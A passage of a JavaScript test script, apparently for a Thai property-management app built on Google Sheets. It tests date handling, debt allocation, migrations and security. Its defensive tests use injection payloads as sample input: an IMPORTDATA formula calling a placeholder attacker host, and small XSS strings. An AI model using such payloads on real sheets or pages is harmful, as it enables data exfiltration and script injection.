  check('ไม่กรอกวันที่เลย ก็ถูกปฏิเสธ',
    api('finance.save', { _key: admKey, record: { kind: 'ค่าไฟฟ้า', amount: 1 } }).ok, false);

  // วันที่ปกติต้องผ่านเหมือนเดิม
  const good = api('finance.save', { _key: admKey,
    record: { date: '15/06/2569', kind: 'ค่าไฟฟ้า', amount: 500 } });
  check('วันที่แบบไทยปกติยังบันทึกได้', good.ok, true);
  if (good.ok) {
    check('แปลงเป็นวันที่สากลให้ถูก', good.data.date, '2026-06-15');
    check('เดือนถูกเติมให้ถูกต้อง', good.data.month, 6);
    api('finance.delete', { _key: admKey, id: good.data.id });
  }

  // ยอดรวมของปีต้องเท่ากับผลรวมรายเดือนเสมอ — กราฟกับตัวเลขสรุปจะได้ไม่ขัดกัน
  const s = financeSummary_('2026');
  check('ยอดรายรับรวมทั้งปี = ผลรวมรายเดือน',
    Math.round(s.byMonth.reduce((a, m) => a + m.income, 0)), Math.round(s.income));
  check('ยอดรายจ่ายรวมทั้งปี = ผลรวมรายเดือน',
    Math.round(s.byMonth.reduce((a, m) => a + m.expense, 0)), Math.round(s.expense));
}

console.log('\n── 26. ปี ค.ศ. ทั้งระบบ ──');
{
  // ข้อมูลในชีตเก็บเป็น ค.ศ. เสมอ ไม่ว่าจะตั้งค่าแสดงผลเป็นอะไร
  check('ค่าตั้งต้นคือ ค.ศ.', getSetting_('date_format', ''), 'ค.ศ. (2026)');
  check('วันที่ในชีตเป็น ค.ศ.', readRows_(SHEETS.FINANCE)[0].date.slice(0, 4), '2026');
  check('คอลัมน์ปีเป็น ค.ศ.', readRows_(SHEETS.FINANCE)[0].year, 2026);

  check('แสดงวันที่เป็น ค.ศ.', thDate_('2026-04-26'), '26 เม.ย. 2026');
  setSetting_('date_format', 'พ.ศ. (2569)');
  check('สลับเป็น พ.ศ. แล้วแสดงตาม', thDate_('2026-04-26'), '26 เม.ย. 2569');
  check('สลับแล้วข้อมูลในชีตไม่ขยับ', readRows_(SHEETS.FINANCE)[0].date.slice(0, 4), '2026');
  setSetting_('date_format', 'ค.ศ. (2026)');
  check('สลับกลับได้', thDate_('2026-04-26'), '26 เม.ย. 2026');

  // ช่อง "งวดที่" เป็นข้อความอิสระ ชีตเดิมกรอกเป็น พ.ศ. ไว้ ต้องแปลงจริง
  check('แปลง "7/2569" เป็น ค.ศ.', installmentToCE_('7/2569'), '7/2026');
  check('แปลง "2565" เป็น ค.ศ.', installmentToCE_('2565'), '2022');
  check('ค.ศ. อยู่แล้ว ไม่แปลงซ้ำ', installmentToCE_('12/2026'), '12/2026');
  check('ช่องว่างไม่พัง', installmentToCE_(''), '');
  // ต้องไม่ไปแตะเลขที่บังเอิญคล้ายปี
  check('ชื่อร้านที่มีเลขคล้ายปี ไม่ถูกแปลง',
    installmentToCE_('ร้าน ฟาฮาน่า แมทเทรส 2560 จำกัด'), 'ร้าน ฟาฮาน่า แมทเทรส 2560 จำกัด');
  check('รหัสรายการที่มีเลขคล้ายปี ไม่ถูกแปลง',
    installmentToCE_('BUY-MTL6QOVE2531'), 'BUY-MTL6QOVE2531');

  const pays = readRows_(SHEETS.DEBT_PAYMENTS);
  check('ไม่มีงวดไหนเป็น พ.ศ. เหลืออยู่',
    pays.filter(function (r) { return /^(\d{1,2}\/)?25\d{2}$/.test(String(r.installment || '')); }).length, 0);
  check('ช่องงวดยังมีค่าอยู่ครบ ไม่ได้ถูกล้างทิ้ง',
    pays.filter(function (r) { return String(r.installment || '').trim(); }).length > 30, true);
}

console.log('\n── 27. เปลี่ยนสถานะล้างแอร์จากตารางตรง ๆ ──');
{
  const admKey = getSetting_('admin_token', '');
  const booked = api('ac.save', { _key: admKey,
    record: { room: '111', bookDate: '2026-09-20', status: 'นัดหมายแล้ว' } }).data;

  // กดเป็น "ดำเนินการแล้ว" ทั้งที่ยังไม่เคยกรอกวันที่ = เพิ่งล้างเสร็จวันนี้
  // ต้องเติมวันที่ให้ ไม่งั้นช่องห้องจะยังขึ้นว่ายังไม่เคยล้าง ทั้งที่แถวบอกว่าล้างแล้ว
  const r = api('ac.setStatus', { _key: admKey, id: booked.id, status: 'ดำเนินการแล้ว' });
  check('เปลี่ยนสถานะได้โดยไม่ต้องส่งข้อมูลทั้งแถว', r.ok, true);
  check('สถานะเปลี่ยนจริง', r.data.status, 'ดำเนินการแล้ว');
  check('เติมวันที่ดำเนินการให้เมื่อยังไม่มี', r.data.serviceDate, todayIso_());
  check('บอกหน้าเว็บด้วยว่าเติมวันที่ให้', r.data.filledDate, todayIso_());
  check('ช่องอื่นไม่ถูกล้าง', r.data.room, '111');

  // เปลี่ยนสถานะอื่นต้องไม่ไปลบวันที่ที่เคยบันทึกไว้
  const back = api('ac.setStatus', { _key: admKey, id: booked.id, status: 'เลื่อนนัด' });
  check('เปลี่ยนสถานะกลับ ไม่ลบวันที่ที่บันทึกไว้แล้ว', back.data.serviceDate, todayIso_());
  check('ไม่เติมวันที่ซ้ำเมื่อมีอยู่แล้ว', back.data.filledDate, '');

  // รับเฉพาะสถานะที่มีจริง
  check('สถานะนอกรายการ ถูกปฏิเสธ',
    api('ac.setStatus', { _key: admKey, id: booked.id, status: 'อะไรก็ไม่รู้' }).ok, false);
  check('สถานะว่าง ถูกปฏิเสธ',
    api('ac.setStatus', { _key: admKey, id: booked.id, status: '' }).ok, false);
  check('รหัสที่ไม่มีอยู่ ถูกปฏิเสธ',
    api('ac.setStatus', { _key: admKey, id: 'ไม่มีจริง', status: 'ยกเลิก' }).ok, false);

  // คนที่ดูอย่างเดียวเปลี่ยนไม่ได้
  setSetting_('share_link_enabled', 'เปิด');
  check('ลิงก์ดูอย่างเดียวเปลี่ยนสถานะไม่ได้',
    api('ac.setStatus', { _key: getSetting_('view_token', ''), id: booked.id, status: 'ยกเลิก' }).ok, false);
  setSetting_('share_link_enabled', 'ปิด');

  // มีบันทึกไว้ว่าใครเปลี่ยนอะไร
  const log = readRows_(SHEETS.LOG).filter(function (l) { return l.action === 'เปลี่ยนสถานะล้างแอร์'; });
  check('มีบันทึกใน ActivityLog', log.length > 0, true);

  api('ac.delete', { _key: admKey, id: booked.id });
  check('ลบรายการทดสอบแล้วจำนวนกลับเท่าเดิม', readRows_(SHEETS.AC_SERVICE).length, 41);
}

console.log('\n── 28. ตัดหนี้ก้อนเก่าก่อน + ปรับยอดให้ตรงยอดจริง ──');
{
  const admKey = getSetting_('admin_token', '');
  const main = debtSummary_('หนี้หลัก', 'all');
  const card = t => main.debts.find(x => x.title.indexOf(t) >= 0);
  const land = card('ซื้อที่ดิน'), build = card('ค่าก่อสร้าง'), design = card('ค่าเขียนแบบ');
  check('จ่ายเกิน 4.75 ล้านแล้ว (ตั้งต้นของชุดทดสอบ)', main.paid > 4751000, true);
  near('ที่ดินเริ่มก่อน ถูกตัดจนเต็มก่อน', land.paid, 4700000, 0);
  check('ที่ดินขึ้นว่าปิดแล้ว', land.settled, true);
  near('ค่าเขียนแบบ (เริ่มวันเดียวกับค่าก่อสร้าง แต่ก้อนเล็กกว่า) ปิดก่อน', design.paid, 51000, 0);
  near('ที่เหลือทั้งหมดลงค่าก่อสร้าง', build.paid, main.paid - 4751000, 1);
  check('ค่าก่อสร้างยังไม่ปิด', build.settled, false);
  near('ผลรวมรายก้อน = ยอดชำระทั้งบัญชี', land.paid + build.paid + design.paid, main.paid, 1);

  // ไล่ตามวันที่ชำระ ไม่ใช่ตามลำดับในชีต: งวดเก่าสุดต้องไปลงที่ดิน
  const allPays = listDebtPayments_(null, 'all');
  debtGraph_(readRows_(SHEETS.DEBTS), allPays);
  const oldest = allPays.filter(x => x.ledger === 'หนี้หลัก').slice(-1)[0];
  check('งวดแรกสุดไปลงที่ดิน', oldest._toDebts[0], land.id);

  // ── ปรับยอดค่าก่อสร้างให้ตรงยอดจริง ──
  const target = build.remaining - 180346;
  const r = api('debt.reconcile', { _key: admKey, debtId: build.id, actualRemaining: target, payDate: '2026-10-20' });
  check('ปรับยอดสำเร็จ', r.ok, true);
  near('บันทึกเป็นรายการเท่าส่วนต่าง', r.data.principal, 180346, 0);
  check('ช่องทางเป็น "ปรับยอด"', r.data.channel, 'ปรับยอด');
  check('ผูกกับก้อนค่าก่อสร้าง', r.data.debtId, build.id);
  const after = debtSummary_('หนี้หลัก', 'all');
  near('ค่าก่อสร้างคงเหลือตรงยอดจริง', after.debts.find(x => x.id === build.id).remaining, target, 0);
  near('คงเหลือทั้งบัญชีลดตาม', after.remaining, main.remaining - 180346, 1);
  check('ไม่นับเป็นจำนวนครั้งที่โอน', after.paymentCount, main.paymentCount);
  near('ไม่นับเป็นยอดผ่อนรายปี', after.byYear.reduce((a, y) => a + y.principal, 0),
    main.byYear.reduce((a, y) => a + y.principal, 0), 0);
  near('แต่บอกไว้ว่ามีการปรับยอด', after.adjusted, 180346, 0);
  check('คาดการณ์ปิดหนี้ไม่ถูกปั่นด้วยรายการปรับยอด', after.forecast.avgPerMonth, main.forecast.avgPerMonth);
  check('ปรับซ้ำด้วยยอดเดิม ถูกปฏิเสธ',
    api('debt.reconcile', { _key: admKey, debtId: build.id, actualRemaining: target }).ok, false);
  check('ยอดติดลบ ถูกปฏิเสธ',
    api('debt.reconcile', { _key: admKey, debtId: build.id, actualRemaining: -1 }).ok, false);
  check('ยอดเกินยอดตั้งต้น ถูกปฏิเสธ',
    api('debt.reconcile', { _key: admKey, debtId: build.id, actualRemaining: 9999999 }).ok, false);
  setSetting_('share_link_enabled', 'เปิด');
  check('ลิงก์ดูอย่างเดียวปรับยอดไม่ได้',
    api('debt.reconcile', { _key: getSetting_('view_token', ''), debtId: build.id, actualRemaining: 1 }).ok, false);
  setSetting_('share_link_enabled', 'ปิด');

  // ปรับขึ้นก็ได้ (เช่น บันทึกเกินไว้)
  const up = api('debt.reconcile', { _key: admKey, debtId: build.id, actualRemaining: target + 1000 });
  near('ปรับยอดขึ้น = รายการติดลบ', up.data.principal, -1000, 0);
  near('ยอดคงเหลือขยับขึ้นตาม', debtSummary_('หนี้หลัก', 'all').debts.find(x => x.id === build.id).remaining, target + 1000, 0);

  deleteDebtPayment_(r.data.id); deleteDebtPayment_(up.data.id);
  near('ลบรายการปรับยอดแล้วกลับเป็นเดิม', debtSummary_('หนี้หลัก', 'all').remaining, main.remaining, 1);
}

console.log('\n── 28b. จ่ายคืนก้อนย่อยตอนก้อนแม่เต็มแล้ว ส่วนเกินต้องไหลต่อ (เคสจริงจากหน้าจอ) ──');
{
  const debts = readRows_(SHEETS.DEBTS);
  const land = debts.find(d => d.title.indexOf('ซื้อที่ดิน') >= 0);
  const pata = debts.find(d => d.title.indexOf('ป้าตา') >= 0);
  const build = debts.find(d => d.title.indexOf('ค่าก่อสร้าง') >= 0);
  const design = debts.find(d => d.title.indexOf('ค่าเขียนแบบ') >= 0);
  const before = debtSummary_('หนี้หลัก', 'all');
  const sumRemain = s => s.debts.reduce((a, x) => a + x.remaining, 0);
  near('ก่อนเริ่ม: ผลรวมคงเหลือรายก้อน = คงเหลือทั้งบัญชี', sumRemain(before), before.remaining, 1);

  // จ่ายคืนป้าตาครบ 1 ล้าน ทั้งที่ค่าที่ดินถูกตัดเต็มไปแล้ว
  const pay = saveDebtPayment_({ ledger: 'หนี้รอง', debtId: pata.id, payDate: '2026-10-01', principal: 1000000 });
  const s1 = debtSummary_('หนี้หลัก', 'all');
  near('ยอดชำระทั้งบัญชีเพิ่ม 1 ล้าน', s1.paid, before.paid + 1000000, 1);
  near('ที่ดินยังเต็มพอดี ไม่เกิน', s1.debts.find(x => x.id === land.id).paid, 4700000, 0);
  near('ส่วนเกินไหลไปค่าก่อสร้าง ไม่หายไปไหน',
    s1.debts.find(x => x.id === build.id).paid, before.debts.find(x => x.id === build.id).paid + 1000000, 1);
  near('ผลรวมคงเหลือรายก้อน = คงเหลือทั้งบัญชี', sumRemain(s1), s1.remaining, 1);

  // ผูกค่าเขียนแบบเป็นก้อนย่อยของค่าก่อสร้าง (แบบที่เจอในหน้าจอ) ตัวเลขรวมยังต้องตรง
  saveDebt_(Object.assign({}, design, { parentId: build.id }));
  const s2 = debtSummary_('หนี้หลัก', 'all');
  near('ผูกแล้ว: ผลรวมคงเหลือรายก้อน = คงเหลือทั้งบัญชี', sumRemain(s2), s2.remaining, 1);
  near('ผูกแล้ว: ยอดชำระรวมไม่เปลี่ยน', s2.paid, s1.paid, 1);
  saveDebt_(Object.assign({}, design, { parentId: '' }));
  near('ปลดแล้ว: ค่าเขียนแบบกลับมาปิดครบ', debtSummary_('หนี้หลัก', 'all').debts.find(x => x.id === design.id).paid, 51000, 0);

  deleteDebtPayment_(pay.id);
  near('ลบแล้วกลับเป็นเดิม', debtSummary_('หนี้หลัก', 'all').remaining, before.remaining, 1);
}

console.log('\n── 29. ช่องงวดที่ชีตแอบแปลงเป็นวันที่ ──');
{
  // ของจริงเกิดแบบนี้: พิมพ์ "7/2569" ลงชีต ชีตเก็บเป็นวันที่ 1 ก.ค. ปี 2569
  check('ตัวจำลองแปลงแบบชีตจริง', require('./mock-gas.js').sheetsCoerce('7/2569') instanceof Date, true);
  check('วันที่ 1 อ่านกลับเป็น เดือน/ปี', textFromCell_(new Date(2569, 6, 1)), '7/2569');
  check('วันอื่นอ่านเป็น yyyy-mm-dd', textFromCell_(new Date(2026, 6, 15)), '2026-07-15');
  check('ข้อความยาวที่เคยถูกเขียนกลับลงชีต อ่านได้',
    textFromCell_('Sat Jul 01 2569 00:00:00 GMT+0700 (Indochina Time)'), '7/2569');
  check('ข้อความปกติไม่ถูกแตะ', textFromCell_('งวดพิเศษ'), 'งวดพิเศษ');

  const sh = getSpreadsheet_().getSheetByName(SHEETS.DEBT_PAYMENTS);
  const col = SCHEMA[SHEETS.DEBT_PAYMENTS].findIndex(c => c.key === 'installment') + 1;
  const rows = readRows_(SHEETS.DEBT_PAYMENTS);
  sh.getRange(rows[0]._row, col).setValue(new Date(2569, 6, 1));
  sh.getRange(rows[1]._row, col).setValue('Sat Aug 01 2569 00:00:00 GMT+0700 (Indochina Time)');
  check('อ่านเซลล์วันที่เป็นงวดได้', readRows_(SHEETS.DEBT_PAYMENTS)[0].installment, '7/2569');

  props_().setProperty('SCHEMA_VERSION', '8');
  runMigrations_();
  const fixed = readRows_(SHEETS.DEBT_PAYMENTS);
  check('ย้ายข้อมูลรุ่น 9: เซลล์วันที่ → 7/2026', fixed[0].installment, '7/2026');
  check('ย้ายข้อมูลรุ่น 9: ข้อความยาว → 8/2026', fixed[1].installment, '8/2026');
  check('เก็บเป็นข้อความถาวรแล้ว ไม่ใช่วันที่', typeof sh.getRange(fixed[0]._row, col).getValue(), 'string');
  check('ไม่มีงวดไหนหน้าตาเป็นวันที่ JS เหลืออยู่',
    fixed.filter(r => /GMT/.test(String(r.installment))).length, 0);

  // บันทึกใหม่ต้องไม่โดนชีตแปลงอีก
  const saved = saveDebtPayment_({ ledger: 'หนี้หลัก', payDate: '2026-09-09', principal: 1, installment: '9/2026' });
  check('ค่าที่ส่งกลับไม่มี \' ติดมา', saved.installment, '9/2026');
  check('อ่านกลับจากชีตได้ 9/2026', findRow_(SHEETS.DEBT_PAYMENTS, saved.id).installment, '9/2026');
  const phone = saveDebtPayment_({ ledger: 'หนี้หลัก', payDate: '2026-09-09', principal: 1, payer: '0812345678' });
  check('เลข 0 นำหน้าไม่หาย', findRow_(SHEETS.DEBT_PAYMENTS, phone.id).payer, '0812345678');
  deleteDebtPayment_(saved.id); deleteDebtPayment_(phone.id);
}

console.log('\n── 30. ก้อนหนี้แสดงสองหน้า (ค่าก่อสร้างในหน้าหนี้สินด้วย) ──');
{
  const find = t => readRows_(SHEETS.DEBTS).find(d => d.title.indexOf(t) >= 0);
  let build = find('ค่าก่อสร้าง');
  // เริ่มจากยังไม่แชร์ แล้วให้การย้ายข้อมูลรุ่น 10 ตั้งให้
  saveDebt_(Object.assign({}, build, { alsoIn: '' }));
  props_().setProperty('SCHEMA_VERSION', '9');
  runMigrations_();
  build = find('ค่าก่อสร้าง');
  check('ย้ายข้อมูลรุ่น 10: ค่าก่อสร้างแสดงในหน้าหนี้สินด้วย', build.alsoIn, 'หนี้รอง');
  check('ตั้งเป็นบัญชีเดียวกับตัวเอง ไม่มีผล', saveDebt_(Object.assign({}, build, { alsoIn: 'หนี้หลัก' })).alsoIn, '');
  saveDebt_(Object.assign({}, find('ค่าก่อสร้าง'), { alsoIn: 'หนี้รอง' }));
  build = find('ค่าก่อสร้าง');

  const main0 = debtSummary_('หนี้หลัก', 'all');
  const sub0 = debtSummary_('หนี้รอง', 'all');
  const ov0 = debtOverview_();
  const bCard = sub0.debts.find(x => x.id === build.id);
  check('หน้าหนี้สินมีการ์ดค่าก่อสร้าง', !!bCard, true);
  check('การ์ดบอกว่ามาจากรายการสรุปรวม', bCard && bCard.sharedFrom, 'หนี้หลัก');
  near('การ์ดเดียวกันตัวเลขตรงกันทั้งสองหน้า', bCard.remaining, main0.debts.find(x => x.id === build.id).remaining, 0);
  near('ยอดหนี้หน้าหนี้สินรวมค่าก่อสร้าง', sub0.totalDebt, 1000000 + 8400000, 0);
  near('คงเหลือหน้าหนี้สิน = ผลรวมคงเหลือรายก้อน', sub0.remaining, sub0.debts.reduce((a, x) => a + x.remaining, 0), 1);
  check('รายการสรุปรวมไม่ได้รับผลกระทบ', main0.debts.length, 3);
  // งวดที่คร่อมสองก้อน (ส่วนหนึ่งปิดค่าเขียนแบบ ที่เหลือเข้าค่าก่อสร้าง) ต้องนับแค่ส่วนของค่าก่อสร้าง
  near('หนี้สิน: ยอดรายปีรวมกัน = ชำระแล้ว (ไม่นับงวดที่คร่อมเกิน)',
    sub0.byYear.reduce((a, y) => a + y.principal, 0), sub0.paid, 1);
  near('หนี้สิน: ชำระในปี 2026 ไม่เกินที่จ่ายเข้าก้อนจริง',
    debtSummary_('หนี้รอง', '2026').selectedYearPaid <= sub0.paid + 0.01 ? 1 : 0, 1, 0);

  // บันทึกจากหน้าหนี้สิน ผูกกับค่าก่อสร้าง
  const pay = saveDebtPayment_({ ledger: 'หนี้รอง', debtId: build.id, payDate: '2026-10-20', principal: 80000, interest: 500 });
  check('รายการเป็นของบัญชีที่ก้อนอยู่จริง', pay.ledger, 'หนี้หลัก');
  const main1 = debtSummary_('หนี้หลัก', 'all'), sub1 = debtSummary_('หนี้รอง', 'all');
  near('รายการสรุปรวม: ชำระเพิ่ม 80,000', main1.paid, main0.paid + 80000, 1);
  near('หนี้สิน: ชำระเพิ่ม 80,000 พร้อมกัน', sub1.paid, sub0.paid + 80000, 1);
  near('หนี้สิน: คงเหลือค่าก่อสร้างลดตาม', sub1.debts.find(x => x.id === build.id).remaining, bCard.remaining - 80000, 1);
  near('หนี้สิน: ดอกเบี้ยของก้อนที่แสดงร่วมนับด้วย', sub1.interestPaid, sub0.interestPaid + 500, 0);
  near('ยอดรวมทั้งระบบไม่นับซ้ำ', debtOverview_().paid, ov0.paid + 80000, 1);
  check('อยู่ในรายการของหน้ารายการสรุปรวม', ledgerPayments_('หนี้หลัก', 'all').some(p => p.id === pay.id), true);
  const inSub = ledgerPayments_('หนี้รอง', 'all').find(p => p.id === pay.id);
  check('อยู่ในรายการของหน้าหนี้สินด้วย', !!inSub, true);
  check('บอกว่ามาจากบัญชีไหน', inSub && inSub.sharedFrom, 'หนี้หลัก');

  // แก้จากหน้าไหนก็ได้ผลทั้งสองหน้า
  saveDebtPayment_(Object.assign({}, pay, { principal: 100000 }));
  near('แก้แล้ว รายการสรุปรวมขยับตาม', debtSummary_('หนี้หลัก', 'all').paid, main0.paid + 100000, 1);
  near('แก้แล้ว หนี้สินขยับตาม', debtSummary_('หนี้รอง', 'all').paid, sub0.paid + 100000, 1);

  // โอนเข้ารายการสรุปรวมแบบไม่ระบุก้อน ส่วนที่ไหลไปค่าก่อสร้างโผล่ในหน้าหนี้สินด้วย
  const loose = saveDebtPayment_({ ledger: 'หนี้หลัก', payDate: '2026-10-21', principal: 70000 });
  check('รายการไม่ระบุก้อนที่ไปตัดค่าก่อสร้าง ขึ้นในหน้าหนี้สินด้วย',
    ledgerPayments_('หนี้รอง', 'all').some(p => p.id === loose.id), true);
  near('หนี้สินขยับตาม', debtSummary_('หนี้รอง', 'all').paid, sub0.paid + 170000, 1);
  // งวดเก่าที่ไปตัดค่าที่ดิน ไม่ควรโผล่ในหน้าหนี้สิน
  const oldest = listDebtPayments_('หนี้หลัก', 'all').slice(-1)[0];
  check('งวดที่ไปตัดค่าที่ดิน ไม่ขึ้นในหน้าหนี้สิน', ledgerPayments_('หนี้รอง', 'all').some(p => p.id === oldest.id), false);

  // ลบแล้วกลับทั้งสองหน้า
  deleteDebtPayment_(pay.id); deleteDebtPayment_(loose.id);
  near('ลบแล้ว รายการสรุปรวมกลับเป็นเดิม', debtSummary_('หนี้หลัก', 'all').paid, main0.paid, 1);
  near('ลบแล้ว หนี้สินกลับเป็นเดิม', debtSummary_('หนี้รอง', 'all').paid, sub0.paid, 1);

  // ปิดการแสดงร่วม หน้าหนี้สินกลับเป็นแบบเดิม
  saveDebt_(Object.assign({}, find('ค่าก่อสร้าง'), { alsoIn: '' }));
  near('ปิดแล้ว หน้าหนี้สินเหลือแค่ของตัวเอง', debtSummary_('หนี้รอง', 'all').totalDebt, 1000000, 0);
}

console.log('\n── 31. ตรวจเชิงรุกก่อน deploy: ชีต ความปลอดภัย และการเขียนพร้อมกัน ──');
{
  const st = require('./mock-gas.js').store;
  const admKey = getSetting_('admin_token', '');

  // ── ช่องข้อความที่มีเวลา ห้ามถูกตัดเวลาทิ้ง (เวลาหมดอายุการเข้าใช้งาน / ปลดล็อกบัญชี)
  const timed = new Date('2026-10-22T05:30:15.000Z');
  check('เซลล์วันที่ที่มีเวลา อ่านกลับเป็น ISO เวลาเดิม', textFromCell_(timed), timed.toISOString());
  check('ข้อความวันที่แบบ JS ที่มีเวลา อ่านกลับเวลาเดิม',
    new Date(textFromCell_(String(timed))).getTime(), timed.getTime());
  check('เวลาแบบ ISO ถูกบังคับเป็นข้อความตอนเขียน', serializeValue_(timed.toISOString(), 'text').charAt(0), "'");

  // ── สูตรในช่องข้อความ (formula injection)
  const evil = '=IMPORTDATA("https://evil.example/x")';
  check('ข้อความขึ้นต้นด้วย = ถูกบังคับเป็นข้อความ', serializeValue_(evil, 'text'), "'" + evil);
  const fin = saveFinance_({ date: '2026-10-01', kind: 'รายจ่าย', amount: 10, note: evil });
  check('บันทึกแล้วได้ข้อความเดิม ไม่มี \' ติดมา', fin.note, evil);
  const fin2 = saveFinance_({ date: '2026-10-01', kind: 'รายจ่าย', amount: 10, note: '+SUM(A1)' });
  check('อ่านกลับจากชีตได้ข้อความเดิม', findRow_(SHEETS.FINANCE, fin2.id).note, '+SUM(A1)');
  deleteFinance_(fin2.id);
  deleteFinance_(fin.id);
  check('CSV: ข้อความขึ้นต้นด้วย = ใส่ \' กัน Excel รันสูตร', csvCell_('=1+1'), "'=1+1");
  check('CSV: ตัวเลขติดลบไม่ถูกแตะ', csvCell_(-500), '-500');
  check('CSV: ข้อความ -สูตร ก็กันด้วย', csvCell_('-2+3'), "'-2+3");

  // ── การตั้งค่าที่เป็นตัวเลข 0 นำหน้าต้องไม่หาย
  setSetting_('test_code', '0451');
  check('ค่าตั้งค่า 0 นำหน้าไม่หาย', getSetting_('test_code', ''), '0451');

  // ── ไฟล์สำรองต้องไม่มีกุญแจลับ
  setSetting_('door_code', '0451');
  const dump = exportAll_();
  const leaked = (dump.sheets[SHEETS.SETTINGS] || []).filter(r => SECRET_SETTINGS.indexOf(r.key) >= 0);
  check('ไฟล์สำรอง JSON ไม่มีกุญแจกู้ระบบ/กุญแจแชร์/รหัสประตู', leaked.length, 0);
  const csv = exportCsv_(SHEETS.SETTINGS).content;
  check('CSV ของการตั้งค่าไม่มีกุญแจกู้ระบบ', csv.indexOf(admKey) < 0, true);
  check('CSV ของการตั้งค่าไม่มีแถว door_code', /(^|\n)door_code,/.test(csv), false);
  // ไฟล์ที่ถูกแก้มาฝังกุญแจของคนอื่น ต้องไม่ถูกนำเข้า
  importAll_({ mode: 'merge', data: { sheets: { Settings: [{ key: 'admin_token', label: 'x', value: 'ATTACKER', note: '' }] } } });
  check('นำเข้าไฟล์สำรองเขียนทับกุญแจกู้ระบบไม่ได้', getSetting_('admin_token', ''), admKey);
  const usersBefore = readRows_(SHEETS.USERS).length;
  const r = importAll_({ mode: 'replace', data: { sheets: { Users: [{ username: 'nobody', role: 'ดูอย่างเดียว', status: 'ใช้งาน' }] } } });
  check('แทนที่บัญชีด้วยไฟล์ที่ไม่มีผู้ดูแล ถูกข้าม (กันล็อกทุกคนออก)', readRows_(SHEETS.USERS).length, usersBefore);
  check('บอกเหตุผลที่ข้าม', /ไม่มีผู้ดูแล/.test(String(r[SHEETS.USERS])), true);

  // ── ห้องที่มีอักขระฝังโค้ด
  check('ห้องที่มี <script> ถูกปฏิเสธ',
    api('ac.save', { _key: admKey, record: { room: '1<script>', bookDate: '2026-10-01' } }).ok, false);
  check('ห้องที่มี \' ถูกปฏิเสธ',
    api('repair.save', { _key: admKey, record: { room: "1'onmouseover=alert(1)", reportDate: '2026-10-01', items: 'x' } }).ok, false);
  check('ห้องปกติยังใช้ได้', cleanRoom_(' 201 ', true), '201');
  check('ชื่อพื้นที่ภาษาไทยยังใช้ได้', cleanRoom_('ส่วนกลาง (ชั้น 1)', false), 'ส่วนกลาง (ชั้น 1)');

  // ── ก้อนหนี้ที่ยังมีของผูกอยู่ ลบไม่ได้
  const d1 = saveDebt_({ ledger: 'หนี้รอง', title: 'ทดสอบลบ', principal: 1000, startDate: '2026-01-01' });
  const p1 = saveDebtPayment_({ ledger: 'หนี้รอง', debtId: d1.id, payDate: '2026-02-01', principal: 100 });
  let blocked = ''; try { deleteDebt_(d1.id); } catch (e) { blocked = e.message; }
  check('ก้อนที่มีรายการชำระผูกอยู่ ลบไม่ได้', /รายการชำระผูกอยู่ 1/.test(blocked), true);
  const kid = saveDebt_({ ledger: 'หนี้รอง', title: 'ทดสอบลูก', principal: 10, parentId: d1.id });
  deleteDebtPayment_(p1.id);
  blocked = ''; try { deleteDebt_(d1.id); } catch (e) { blocked = e.message; }
  check('ก้อนที่มีก้อนย่อยผูกอยู่ ลบไม่ได้', /ก้อนหนี้ 1 ก้อน/.test(blocked), true);
  deleteDebt_(kid.id); deleteDebt_(d1.id);
  check('ปลดของที่ผูกแล้ว ลบได้', findRow_(SHEETS.DEBTS, d1.id), null);
  // รายการเก่าที่ผูกกับก้อนที่ถูกลบไปแล้ว ยังแก้ได้
  const orphan = saveDebtPayment_({ ledger: 'หนี้รอง', debtId: 'DEBT-ไม่มีแล้ว', payDate: '2026-02-02', principal: 5 });
  check('รายการที่ผูกกับก้อนที่ไม่มีแล้ว บันทึกได้ (ปลดการผูกให้)', orphan.debtId, '');
  deleteDebtPayment_(orphan.id);

  // ── เลขแถวเลื่อนระหว่างอ่านกับเขียน (มีคนลบแถวข้างบนไปก่อน)
  const a = saveFinance_({ date: '2026-10-02', kind: 'รายจ่าย', note: 'แถว A', amount: 1 });
  const b = saveFinance_({ date: '2026-10-03', kind: 'รายจ่าย', note: 'แถว B', amount: 2 });
  const c = saveFinance_({ date: '2026-10-04', kind: 'รายจ่าย', note: 'แถว C', amount: 3 });
  const staleC = findRow_(SHEETS.FINANCE, c.id);         // อ่านไว้ก่อน
  deleteFinance_(a.id);                                  // แล้วมีคนลบแถวข้างบน
  updateRow_(SHEETS.FINANCE, staleC._row, Object.assign({}, staleC, { note: 'แถว C แก้แล้ว' }));
  check('แก้ด้วยเลขแถวเก่า: แก้ถูกรายการ', findRow_(SHEETS.FINANCE, c.id).note, 'แถว C แก้แล้ว');
  check('แก้ด้วยเลขแถวเก่า: รายการอื่นไม่ถูกทับ', findRow_(SHEETS.FINANCE, b.id).note, 'แถว B');
  const staleB = findRow_(SHEETS.FINANCE, b.id);
  const z = saveFinance_({ date: '2026-10-05', kind: 'รายจ่าย', note: 'แถว Z', amount: 4 });
  deleteRow_(SHEETS.FINANCE, staleB._row + 1, staleB);   // เลขแถวผิด แต่บอกว่าต้องการลบ B
  check('ลบด้วยเลขแถวผิด: ลบถูกรายการ', findRow_(SHEETS.FINANCE, b.id), null);
  check('ลบด้วยเลขแถวผิด: รายการอื่นยังอยู่', !!findRow_(SHEETS.FINANCE, c.id) && !!findRow_(SHEETS.FINANCE, z.id), true);
  let gone = ''; try { updateRow_(SHEETS.FINANCE, staleB._row, staleB); } catch (e) { gone = e.message; }
  check('แก้รายการที่ถูกลบไปแล้ว: ไม่เขียนทับอะไร และบอกให้โหลดใหม่', /ถูกลบหรือย้าย/.test(gone), true);
  deleteFinance_(c.id); deleteFinance_(z.id);

  // ── คำสั่งเขียนต้องรอคิวกัน และคืนคิวเสมอแม้เกิด error
  const taken0 = st.locks.taken;
  api('finance.save', { _key: admKey, record: { date: 'ไม่ใช่วันที่', kind: 'รายจ่าย', amount: 1 } });
  check('คำสั่งเขียนเข้าคิว', st.locks.taken > taken0, true);
  check('error แล้วก็ยังคืนคิว', st.locks.held, 0);
  const taken1 = st.locks.taken;
  api('debt.summary', { _key: admKey, ledger: 'หนี้หลัก', year: 'all' });
  check('คำสั่งอ่านไม่ต้องรอคิว', st.locks.taken, taken1);

  // ── ล็อกซ้อนกันในคำสั่งเดียวกันต้องไม่ค้างตัวเอง และคืนเสมอ
  const t0 = st.locks.taken;
  const inner = withScriptLock_(() => withScriptLock_(() => 'ok'));
  check('ล็อกซ้อนกัน: ทำงานได้ ไม่ค้าง', inner, 'ok');
  check('ล็อกซ้อนกัน: ขอคิวจริงแค่ครั้งเดียว', st.locks.taken - t0, 1);
  try { withScriptLock_(() => { throw new Error('พัง'); }); } catch (e) {}
